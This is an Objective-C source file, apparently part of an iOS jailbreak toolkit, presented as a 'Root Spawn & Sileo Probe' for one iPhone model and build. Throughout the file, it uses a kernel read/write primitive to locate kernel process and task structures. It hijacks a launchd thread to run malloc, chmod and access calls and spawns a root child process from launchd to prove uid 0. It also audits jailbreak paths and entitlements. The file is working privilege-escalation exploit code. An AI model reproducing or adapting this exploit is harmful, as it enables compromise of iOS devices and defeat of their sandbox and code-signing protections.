// Sources/Modules/KPJailbreakSpawnModule.m
#import "KPJailbreakSpawnModule.h"
#import "KPRootRemoteCallModule.h"
#import "KPSoftSymbols.h"
#import "KPStage3KernelHelpers.h"
#import "KPLog.h"
#import "krw.h"

#import <dlfcn.h>
#import <mach/mach.h>
#import <objc/message.h>
#import <stddef.h>
#import <stdint.h>
#import <string.h>
#import <sys/stat.h>
#import <sys/wait.h>
#import <unistd.h>

static const uint32_t kKJProcTaskOff = 0x768;
static const uint32_t kKJTROTaskOff = 0x28;

typedef struct {
    const char *path;
    uint32_t mode;
    BOOL canSpawn;
    const char *arg1;
    uint32_t off;
    int32_t accRet;
} KJPathItem;

@interface KPJailbreakSpawnModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@property (nonatomic, assign) BOOL excludedFromRunAll;
@property (nonatomic, assign, readwrite) BOOL lastRunPassed;
@property (nonatomic, copy, readwrite) NSString *statusSummary;
@end

@implementation KPJailbreakSpawnModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"stage3.jailbreak.root_spawn_probe";
        _title = @"Root Spawn & Sileo Probe";
        _subtitle = @"posix_spawn child from launchd uid=0 + waitpid/stdout + preboot/Sileo audit";
        _icon = @"hammer.fill";
        _section = KPTestSectionRoot;
        _excludedFromRunAll = YES;
        _lastRunPassed = NO;
        _statusSummary = @"Not run";
    }
    return self;
}

static BOOL KJIsSileoInstalledInWorkspace(NSString **bundleURLOut) {
    Class wsCls = NSClassFromString(@"LSApplicationWorkspace");
    if (!wsCls) return NO;
    SEL defSel = NSSelectorFromString(@"defaultWorkspace");
    SEL instSel = NSSelectorFromString(@"applicationIsInstalled:");
    if (![wsCls respondsToSelector:defSel]) return NO;
    id ws = ((id (*)(Class, SEL))objc_msgSend)(wsCls, defSel);
    if (!ws || ![ws respondsToSelector:instSel]) return NO;
    BOOL installed = ((BOOL (*)(id, SEL, NSString *))objc_msgSend)(ws, instSel, @"org.coolstar.SileoStore");
    if (installed && bundleURLOut) {
        Class proxyCls = NSClassFromString(@"LSApplicationProxy");
        SEL pSel = NSSelectorFromString(@"applicationProxyForIdentifier:");
        if (proxyCls && [proxyCls respondsToSelector:pSel]) {
            id proxy = ((id (*)(Class, SEL, NSString *))objc_msgSend)(proxyCls, pSel, @"org.coolstar.SileoStore");
            SEL urlSel = NSSelectorFromString(@"bundleURL");
            if (proxy && [proxy respondsToSelector:urlSel]) {
                NSURL *u = ((NSURL *(*)(id, SEL))objc_msgSend)(proxy, urlSel);
                *bundleURLOut = u.path;
            }
        }
    }
    return installed;
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString string];
    [report appendString:@"=== KexProofV6 · Root Spawn & Sileo Feasibility Probe ===\n"];

    NSString *machine = KPS3SysctlString("hw.machine");
    NSString *build = KPS3SysctlString("kern.osversion");
    [report appendFormat:@"Device: %@ / %@ | pid=%d uid=%d euid=%d\n",
     machine, build, getpid(), getuid(), geteuid()];

    self.lastRunPassed = NO;
    self.statusSummary = @"Failed";

    if (![machine isEqualToString:@"iPhone16,1"] || ![build isEqualToString:@"24A446"]) {
        self.statusSummary = @"Target mismatch (not 24A446)";
        [report appendString:@"VERDICT: TARGET_MISMATCH\n"];
        return report;
    }
    if (!krw_is_ready()) {
        self.statusSummary = @"KRW not ready";
        [report appendString:@"BLOCKED: KRW is not initialized. Tap 'KRW (Terminus)' first.\nVERDICT: KRW_NOT_READY\n"];
        return report;
    }

    KRWInfo info = krw_info();
    uint64_t slide = info.kernelSlide;
    BOOL bulkActive = KPS3BeginBulkSession(report);
    if (!bulkActive) {
        self.statusSummary = @"Bulk session unavailable";
        [report appendString:@"VERDICT: BULK_SESSION_UNAVAILABLE\n"];
        return report;
    }

    NSString *verdict = @"SPAWN_PROBE_ABORT";
    NSString *summary = @"Aborted";

    @try {
        uint64_t roStart = 0, roEnd = 0;
        KPRead64(KP24A446ROZoneBoundsUnslid + slide, &roStart);
        KPRead64(KP24A446ROZoneBoundsUnslid + 8 + slide, &roEnd);
        KPRSetROZoneBounds(roStart, roEnd);
        if (!roStart || roEnd <= roStart) {
            verdict = @"ROZONE_BOUNDS_FAIL";
            summary = @"RO-zone bounds read failed";
        } else {
            uint64_t selfProc = KPFindSelfProc24A446(slide, report);
            uint64_t selfTask = selfProc ? (selfProc + kKJProcTaskOff) : 0;
            uint64_t procRO = selfProc ? KPRReadKObjPtr(selfProc + KP24A446ProcROOffset) : 0;
            uint64_t prTask = procRO ? KPRReadKObjPtr(procRO + KP24A446ProcROTaskOffset) : 0;
            uint64_t taskPortKobj = selfTask ? KPRThreadByPort(selfTask, mach_task_self()) : 0;
            mach_port_t selfMach = mach_thread_self();
            uint64_t selfThreadKobj = selfTask ? KPRThreadByPort(selfTask, selfMach) : 0;
            KPRDeallocPort(selfMach);
            uint64_t selfTro = selfThreadKobj ? KPRTroForThread(selfThreadKobj) : 0;
            uint64_t selfTroTask = selfTro ? KPRReadKObjPtr(selfTro + kKJTROTaskOff) : 0;
            BOOL layoutOK = (selfProc != 0 && selfTask != 0 && prTask == selfTask &&
                             taskPortKobj == selfTask && selfTro != 0 &&
                             selfTroTask == selfTask);
            [report appendFormat:@"preflight: layoutOK=%d selfTask=0x%llx\n",
             layoutOK, (unsigned long long)selfTask];

            if (!layoutOK) {
                verdict = @"PREFLIGHT_LAYOUT_FAIL";
                summary = @"Preflight layout mismatch (0 writes)";
            } else {
                uint64_t localScrSlide = KPRLocalSharedCacheSlide();
                uint32_t taskSharedOff = 0;
                if (localScrSlide && localScrSlide < 0x100000000ULL) {
                    uint8_t blob[0x200];
                    if (KPRReadBuf(selfTask + 0x500, blob, sizeof(blob))) {
                        for (size_t o = 0; o + 4 <= sizeof(blob); o += 4) {
                            uint32_t v = 0;
                            memcpy(&v, blob + o, 4);
                            if (v == (uint32_t)localScrSlide) {
                                taskSharedOff = (uint32_t)(0x500 + o);
                                break;
                            }
                        }
                    }
                }

                uint64_t launchdProc = KPS3FindProcByPid24A446(1, slide, report);
                uint64_t launchdTask = launchdProc ? (launchdProc + kKJProcTaskOff) : 0;
                uint64_t lProcRO = launchdProc ? KPRReadKObjPtr(launchdProc + KP24A446ProcROOffset) : 0;
                uint64_t lPrTask = lProcRO ? KPRReadKObjPtr(lProcRO + KP24A446ProcROTaskOffset) : 0;
                uint32_t lPid = 0, lCredUid = UINT32_MAX;
                if (launchdProc) KPRead32(launchdProc + KP24A446ProcPidOffset, &lPid);
                uint64_t lUcred = lProcRO ? KPRReadKObjPtr(lProcRO + KP24A446ProcROUcredOffset) : 0;
                if (lUcred) KPRead32(lUcred + KP24A446UcredPosixOffset, &lCredUid);

                [report appendFormat:@"launchd: proc=0x%llx task=0x%llx pid=%u ucredUid=%u\n",
                 (unsigned long long)launchdProc, (unsigned long long)launchdTask,
                 lPid, lCredUid];

                if (!launchdProc || lPid != 1 || lPrTask != launchdTask || lCredUid != 0) {
                    verdict = @"LAUNCHD_PROC_VALIDATION_FAIL";
                    summary = @"launchd validation failed";
                } else {
                    int64_t fnAdjust = 0;
                    if (taskSharedOff && localScrSlide) {
                        uint32_t tScr = 0;
                        if (KPRRead32(launchdTask + taskSharedOff, &tScr) && tScr != 0 &&
                            tScr != (uint32_t)localScrSlide && tScr < 0x10000000U) {
                            fnAdjust = (int64_t)tScr - (int64_t)(uint32_t)localScrSlide;
                        }
                    }

                    KPRSession ls;
                    NSString *ldVerdict = nil;
                    NSString *ldSummary = nil;
                    if (!KPRLaunchdSessionStart(&ls, launchdTask, slide, selfTask,
                                                report, "spawn-ld", &ldVerdict, &ldSummary)) {
                        verdict = ldVerdict ?: @"LAUNCHD_SESSION_START_FAIL";
                        summary = ldSummary ?: @"launchd session start failed";
                    } else {
                        uint64_t lbuf = 0;
                        uint64_t freeFn = KPRTargetFn(KPRFnAddr("free"), fnAdjust);
                        BOOL ldRestored = NO;
                        @try {
                            uint64_t mallocFn = KPRTargetFn(KPRFnAddr("malloc"), fnAdjust);
                            uint64_t memsetFn = KPRTargetFn(KPRFnAddr("memset"), fnAdjust);
                            uint64_t setjmpFn = KPRTargetFn(KPRFnAddr("setjmp"), fnAdjust);
                            if (!setjmpFn) setjmpFn = KPRTargetFn(KPRFnAddr("_setjmp"), fnAdjust);
                            uint64_t accessFn = KPRTargetFn(KPRFnAddr("access"), fnAdjust);
                            uint64_t chmodFn = KPRTargetFn(KPRFnAddr("chmod"), fnAdjust);

                            KJPathItem items[] = {
                                { "/usr/bin/id", X_OK, YES, NULL, 0, -999 },
                                { "/bin/id", X_OK, YES, NULL, 0, -999 },
                                { "/usr/bin/env", X_OK, YES, NULL, 0, -999 },
                                { "/usr/bin/uname", X_OK, YES, NULL, 0, -999 },
                                { "/sbin/launchctl", X_OK, YES, "version", 0, -999 },
                                { "/bin/launchctl", X_OK, YES, "version", 0, -999 },
                                { "/var/jb", F_OK, NO, NULL, 0, -999 },
                                { "/private/preboot", F_OK, NO, NULL, 0, -999 },
                                { "/private/preboot", W_OK, NO, NULL, 0, -999 },
                                { "/var/jb/Applications/Sileo.app/Sileo", X_OK, NO, NULL, 0, -999 },
                                { "/bin/sh", X_OK, NO, NULL, 0, -999 },
                                { "/usr/bin/dpkg", X_OK, NO, NULL, 0, -999 },
                                { "/usr/bin/apt", X_OK, NO, NULL, 0, -999 },
                                { "/usr/libexec/xpcproxy", X_OK, NO, NULL, 0, -999 },
                            };
                            const int nItems = (int)(sizeof(items) / sizeof(items[0]));

                            NSString *helperPathObj = [NSBundle.mainBundle.bundlePath stringByAppendingPathComponent:@"kphelper"];
                            const char *helperCPath = helperPathObj.fileSystemRepresentation;
                            size_t helperCLen = strlen(helperCPath) + 1;
                            BOOL helperLocalExists = [NSFileManager.defaultManager fileExistsAtPath:helperPathObj];
                            struct stat helperSt = {0};
                            int helperStatRet = (helperLocalExists && stat(helperCPath, &helperSt) == 0) ? 0 : -1;
                            [report appendFormat:@"bundle kphelper: path=%s localExists=%d stat=%d mode=0%o strlen=%zu\n",
                             helperCPath, helperLocalExists, helperStatRet,
                             (unsigned)(helperStatRet == 0 ? (helperSt.st_mode & 07777) : 0), helperCLen];

                            NSString *selfExecPathObj = NSBundle.mainBundle.executablePath;
                            const char *selfExecCPath = selfExecPathObj ? selfExecPathObj.fileSystemRepresentation : "";
                            size_t selfExecCLen = strlen(selfExecCPath) + 1;
                            struct stat selfExecSt = {0};
                            int selfExecStatRet = (selfExecCPath[0] && stat(selfExecCPath, &selfExecSt) == 0) ? 0 : -1;
                            [report appendFormat:@"bundle selfExec: path=%s stat=%d mode=0%o strlen=%zu\n",
                             selfExecCPath, selfExecStatRet,
                             (unsigned)(selfExecStatRet == 0 ? (selfExecSt.st_mode & 07777) : 0), selfExecCLen];

                            NSString *docsDir = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject
                                ?: NSTemporaryDirectory();

                            uint8_t strBuf[640];
                            memset(strBuf, 0, sizeof(strBuf));
                            size_t spOff = 0;
                            BOOL strFit = YES;
                            for (int i = 0; i < nItems; i++) {
                                size_t sl = strlen(items[i].path) + 1;
                                if (spOff + sl > sizeof(strBuf)) { strFit = NO; break; }
                                items[i].off = (uint32_t)spOff;
                                memcpy(strBuf + spOff, items[i].path, sl);
                                spOff += sl;
                            }
                            uint32_t versionOff = (uint32_t)spOff;
                            if (strFit && spOff + sizeof("version") <= sizeof(strBuf)) {
                                memcpy(strBuf + spOff, "version", sizeof("version"));
                                spOff += sizeof("version");
                            } else {
                                strFit = NO;
                            }

                            BOOL helperStrFit = (helperCLen > 1 && helperCLen <= 320);
                            BOOL selfExecStrFit = (selfExecCLen > 1 && selfExecCLen <= 320);

                            uint64_t ma[1] = { 0x8000 };
                            BOOL lmallocOK = KPRSessionCall(&ls, mallocFn, ma, 1, NULL, 0, 6000, &lbuf, report, "sp.malloc") &&
                                KPRIsPlausibleUserPtr(lbuf);
                            if (!lmallocOK) lbuf = 0;

                            BOOL planted = lmallocOK && strFit;
                            if (planted) {
                                uint64_t msArgs[3] = { lbuf, 0, 0x8000 };
                                uint64_t msRet = 0;
                                planted = KPRSessionCall(&ls, memsetFn, msArgs, 3, NULL, 0, 6000, &msRet, report, "sp.memset_buf") && msRet == lbuf;
                            }
                            if (planted) {
                                planted = KPRPlantBytes(&ls, setjmpFn, lbuf, strBuf, spOff, report, "sp.plant_table");
                            }
                            uint64_t helperPathAddr = lbuf + 0x2000;
                            if (planted && helperStrFit) {
                                planted = KPRPlantString(&ls, setjmpFn, helperPathAddr, helperCPath, report, "sp.plant_helper");
                            }
                            uint64_t selfExecPathAddr = lbuf + 0x2400;
                            uint64_t kpHelperArgAddr = lbuf + 0x2800;
                            if (planted && selfExecStrFit) {
                                planted = KPRPlantString(&ls, setjmpFn, selfExecPathAddr, selfExecCPath, report, "sp.plant_selfexec") &&
                                    KPRPlantString(&ls, setjmpFn, kpHelperArgAddr, "--kphelper", report, "sp.plant_selfarg");
                            }

                            if (!planted) {
                                verdict = @"STRING_TABLE_PLANT_FAIL";
                                summary = @"String table plant failed";
                                [report appendString:@"String table plant failed; skipping access/spawn steps.\n"];
                            } else {
                                [report appendString:@"\nACCESS TABLE (0 = OK, -1 = denied/missing):\n"];
                                BOOL accessLoopOK = YES;
                                for (int i = 0; i < nItems; i++) {
                                    uint64_t aa[2] = { lbuf + items[i].off, items[i].mode };
                                    uint64_t rr = 0;
                                    BOOL aok = KPRSessionCall(&ls, accessFn, aa, 2, NULL, 0, 5000, &rr, report, "sp.access");
                                    items[i].accRet = aok ? KPRRetInt32(rr) : -999;
                                    [report appendFormat:@"  [%s] mode=%u -> %d\n",
                                     items[i].path, items[i].mode, items[i].accRet];
                                    if (!aok) { accessLoopOK = NO; break; }
                                }

                                int32_t helperAccRet = -999;
                                if (accessLoopOK && helperStrFit) {
                                    uint64_t haa[2] = { helperPathAddr, X_OK };
                                    uint64_t hrr = 0;
                                    if (KPRSessionCall(&ls, accessFn, haa, 2, NULL, 0, 5000, &hrr, report, "sp.access_helper")) {
                                        helperAccRet = KPRRetInt32(hrr);
                                    }
                                    [report appendFormat:@"  [bundle kphelper] mode=%d -> %d\n", X_OK, helperAccRet];
                                    if (helperAccRet != 0 && helperLocalExists && chmodFn) {
                                        uint64_t cha[2] = { helperPathAddr, 0755 };
                                        uint64_t chr = 0;
                                        int32_t chRet = KPRSessionCall(&ls, chmodFn, cha, 2, NULL, 0, 5000, &chr, report, "sp.chmod_helper")
                                            ? KPRRetInt32(chr) : -999;
                                        uint64_t haa2[2] = { helperPathAddr, X_OK };
                                        uint64_t hrr2 = 0;
                                        if (KPRSessionCall(&ls, accessFn, haa2, 2, NULL, 0, 5000, &hrr2, report, "sp.access_helper2")) {
                                            helperAccRet = KPRRetInt32(hrr2);
                                        }
                                        [report appendFormat:@"  [bundle kphelper] chmod(0755)=%d -> mode=%d -> %d\n",
                                         chRet, X_OK, helperAccRet];
                                    }
                                } else {
                                    [report appendFormat:@"  [bundle kphelper] mode=%d -> %d\n", X_OK, helperAccRet];
                                }

                                int32_t selfExecAccRet = -999;
                                if (accessLoopOK && selfExecStrFit) {
                                    uint64_t saa[2] = { selfExecPathAddr, X_OK };
                                    uint64_t srr = 0;
                                    if (KPRSessionCall(&ls, accessFn, saa, 2, NULL, 0, 5000, &srr, report, "sp.access_self")) {
                                        selfExecAccRet = KPRRetInt32(srr);
                                    }
                                }
                                [report appendFormat:@"  [bundle selfExec --kphelper] mode=%d -> %d\n", X_OK, selfExecAccRet];

                                if (!accessLoopOK) {
                                    verdict = @"ACCESS_LOOP_ABORTED";
                                    summary = @"Access check aborted";
                                } else {
                                    BOOL useHelper = (helperAccRet == 0);
                                    BOOL useSelfFallback = (selfExecAccRet == 0);
                                    int bestIdx = -1;
                                    if (!useHelper && !useSelfFallback) {
                                        for (int i = 0; i < nItems; i++) {
                                            if (items[i].canSpawn && items[i].accRet == 0) {
                                                bestIdx = i;
                                                break;
                                            }
                                        }
                                    }
                                    [report appendFormat:@"Selected spawn candidate useHelper=%d useSelf=%d index=%d\n",
                                     useHelper, useSelfFallback, bestIdx];

                                    if (!useHelper && !useSelfFallback && bestIdx < 0) {
                                        verdict = @"NO_SPAWN_CANDIDATE_BINARY";
                                        summary = @"No CLI binary with X_OK found; access table saved";
                                    } else {
                                        KPRSpawnResult sr = {0};
                                        sr.spawnRet = -999;
                                        BOOL helperClean = NO;
                                        const char *activeTarget = "none";

                                        if (useHelper) {
                                            activeTarget = "kphelper";
                                            KPRLaunchdSpawnAndCapture(&ls, fnAdjust, lbuf + 0x4000, helperPathAddr,
                                                                      NULL, 0, docsDir, @"spawn", 2500, YES, &sr, report);
                                            BOOL hExit0 = sr.haveWait && WIFEXITED(sr.waitStatus) && (WEXITSTATUS(sr.waitStatus) == 0);
                                            BOOL hUid0 = [sr.childOutput containsString:@"uid=0"];
                                            helperClean = (sr.called && sr.spawnRet == 0 && hExit0 && hUid0);
                                            if (!helperClean && useSelfFallback) {
                                                [report appendFormat:@"kphelper probe did not complete uid=0 exit=0 (ret=%d pid=%d); falling back to signed main exec --kphelper\n",
                                                 sr.spawnRet, (int)sr.childPid];
                                            }
                                        }

                                        if (!helperClean && useSelfFallback) {
                                            activeTarget = "selfExec --kphelper";
                                            uint64_t extraSelf[1] = { kpHelperArgAddr };
                                            KPRLaunchdSpawnAndCapture(&ls, fnAdjust, lbuf + 0x5000, selfExecPathAddr,
                                                                      extraSelf, 1, docsDir, @"spawn_self", 3500, YES, &sr, report);
                                        } else if (!helperClean && !useHelper && bestIdx >= 0) {
                                            activeTarget = items[bestIdx].path;
                                            uint64_t pathAddr = lbuf + items[bestIdx].off;
                                            uint64_t arg1Addr = items[bestIdx].arg1 ? (lbuf + versionOff) : 0;
                                            uint64_t extra[1] = { arg1Addr };
                                            KPRLaunchdSpawnAndCapture(&ls, fnAdjust, lbuf + 0x4000, pathAddr,
                                                                      arg1Addr ? extra : NULL, arg1Addr ? 1 : 0,
                                                                      docsDir, @"spawn", 2500, YES, &sr, report);
                                        }

                                        if (lbuf && freeFn) {
                                            uint64_t fa[1] = { lbuf };
                                            uint64_t fr = 0;
                                            KPRSessionCall(&ls, freeFn, fa, 1, NULL, 0, 5000, &fr, report, "sp.free_lbuf");
                                            lbuf = 0;
                                        }
                                        ldRestored = KPRSessionStop(&ls, report, "spawn-ld");

                                        BOOL exitedZero = sr.haveWait && WIFEXITED(sr.waitStatus) && (WEXITSTATUS(sr.waitStatus) == 0);
                                        BOOL killedSig = sr.haveWait && WIFSIGNALED(sr.waitStatus);
                                        int exitCode = (sr.haveWait && WIFEXITED(sr.waitStatus)) ? WEXITSTATUS(sr.waitStatus) : -1;
                                        int termSig = killedSig ? WTERMSIG(sr.waitStatus) : 0;
                                        BOOL uid0Found = [sr.childOutput containsString:@"uid=0"];

                                        [report appendFormat:@"\nSPAWN SUMMARY (target=%s):\n"
                                          "  posix_spawn called=%d ret=%d (%s)\n"
                                          "  childPid=%d haveWait=%d stillRunning=%d rawStatus=0x%x (exit=%d sig=%d)\n"
                                          "  child output (%lu chars):\n%@\n"
                                          "  launchd thread restore clean=%d\n"
                                          "  app uid=%d (unchanged; child was spawned from launchd)\n",
                                         activeTarget,
                                         sr.called, sr.spawnRet,
                                         (sr.spawnRet >= 0) ? strerror(sr.spawnRet) : "call-failed",
                                         (int)sr.childPid, sr.haveWait, sr.stillRunning, sr.waitStatus,
                                         exitCode, termSig, (unsigned long)sr.childOutput.length,
                                         sr.childOutput.length ? sr.childOutput : @"(empty)",
                                         ldRestored, getuid()];

                                        if (sr.called && sr.spawnRet == 0 && uid0Found && exitedZero && ldRestored) {
                                            verdict = @"ROOT_SPAWN_UID0_PROVEN";
                                            summary = [NSString stringWithFormat:@"Root child (%s) pid=%d exit=0 + uid=0 OK",
                                                activeTarget, (int)sr.childPid];
                                        } else if (sr.called && sr.spawnRet == 0 && killedSig) {
                                            verdict = @"ROOT_SPAWN_SIGNALED";
                                            summary = [NSString stringWithFormat:@"Child pid=%d killed by signal %d (rst=%d)",
                                                (int)sr.childPid, termSig, ldRestored];
                                        } else if (sr.called && sr.spawnRet == 0) {
                                            verdict = @"ROOT_SPAWN_PROCESS_CREATED";
                                            summary = [NSString stringWithFormat:@"posix_spawn ret=0 pid=%d exit=%d sig=%d uid0=%d (rst=%d)",
                                                (int)sr.childPid, exitCode, termSig, uid0Found, ldRestored];
                                        } else {
                                            verdict = @"ROOT_SPAWN_POSIX_SPAWN_FAIL";
                                            summary = [NSString stringWithFormat:@"posix_spawn failed ret=%d (%s)",
                                                sr.spawnRet, (sr.spawnRet >= 0) ? strerror(sr.spawnRet) : "err"];
                                        }
                                    }
                                }
                            }
                        } @finally {
                            if (ls.active) {
                                if (lbuf && freeFn) {
                                    uint64_t fa[1] = { lbuf };
                                    uint64_t fr = 0;
                                    KPRSessionCall(&ls, freeFn, fa, 1, NULL, 0, 5000, &fr, report, "sp.free_finally");
                                    lbuf = 0;
                                }
                                ldRestored = KPRSessionStop(&ls, report, "spawn-ld");
                                if (!ldRestored && ![summary containsString:@"rst="]) {
                                    summary = [NSString stringWithFormat:@"%@ (rst=%d)", summary, ldRestored];
                                }
                            }
                        }
                    }
                }
            }
        }
    } @finally {
        KPS3EndBulkSession(bulkActive, report);
    }

    NSString *sileoBundlePath = nil;
    BOOL sileoRegistered = KJIsSileoInstalledInWorkspace(&sileoBundlePath);

    typedef int (*KJCsopsFn)(pid_t, unsigned int, void *, size_t);
    KJCsopsFn csopsFn = (KJCsopsFn)dlsym(RTLD_DEFAULT, "csops");
    uint32_t csflags = 0;
    int csOk = (csopsFn && csopsFn(getpid(), 0, &csflags, sizeof(csflags)) == 0);
    BOOL hasPlatform = (KPCopySelfEntitlementValue(@"platform-application") != nil);
    BOOL hasGetTaskAllow = (KPCopySelfEntitlementValue(@"get-task-allow") != nil);

    [report appendFormat:@"\nSILEO / BOOTSTRAP NOTES (local app side):\n"
      "  LSApplicationWorkspace org.coolstar.SileoStore installed=%@ path=%@\n"
      "  csops status=0x%08x (valid=%d get_task_allow=%d platform_binary=%d)\n"
      "  entitlements: platform-application=%@ get-task-allow=%@\n",
     sileoRegistered ? @"YES" : @"NO", sileoBundlePath ?: @"(none)",
     csOk ? csflags : 0, (csflags & 1) != 0, (csflags & 4) != 0, (csflags & 0x04000000) != 0,
     hasPlatform ? @"YES" : @"NO", hasGetTaskAllow ? @"YES" : @"NO"];

    self.lastRunPassed = [verdict isEqualToString:@"ROOT_SPAWN_UID0_PROVEN"];
    self.statusSummary = summary ?: @"Done";
    [report appendFormat:@"\nVERDICT: %@\n", verdict];
    return report;
}

@end
